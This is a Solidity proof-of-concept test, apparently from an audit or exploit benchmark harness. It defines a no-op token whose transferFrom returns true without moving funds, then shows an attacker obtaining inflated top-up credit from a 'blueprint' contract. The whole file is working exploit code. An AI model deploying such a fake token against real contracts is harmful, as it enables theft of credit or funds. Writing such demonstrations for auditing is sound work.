// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract NoopToken_9020_L10_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address, uint256) external pure returns (bool) {
        return true;
    }

    // Returns true but moves no tokens at all.
    function transferFrom(address, address, uint256) external pure returns (bool) {
        return true;
    }
}

contract Exploit_9020_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        NoopToken_9020_L10_r1 token = new NoopToken_9020_L10_r1();
        token.mint(address(0xBEEF), 1_000_000e18);

        // Admin adds the token as an accepted payment address (required by userTopUp).
        blueprint.addPaymentAddress(address(token));

        address attacker = address(0xBEEF);
        _attacker(attacker);

        vm.startPrank(attacker);
        token.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(token), 1_000_000e18);
        vm.stopPrank();

        // Credit was granted in full despite zero tokens actually received.
        assertEq(blueprint.userTopUpMp(attacker, address(token)), 1_000_000e18, "credit not inflated");
        assertEq(token.balanceOf(blueprint.feeCollectionWalletAddress()), 0, "fee wallet unexpectedly received tokens");
    }
}
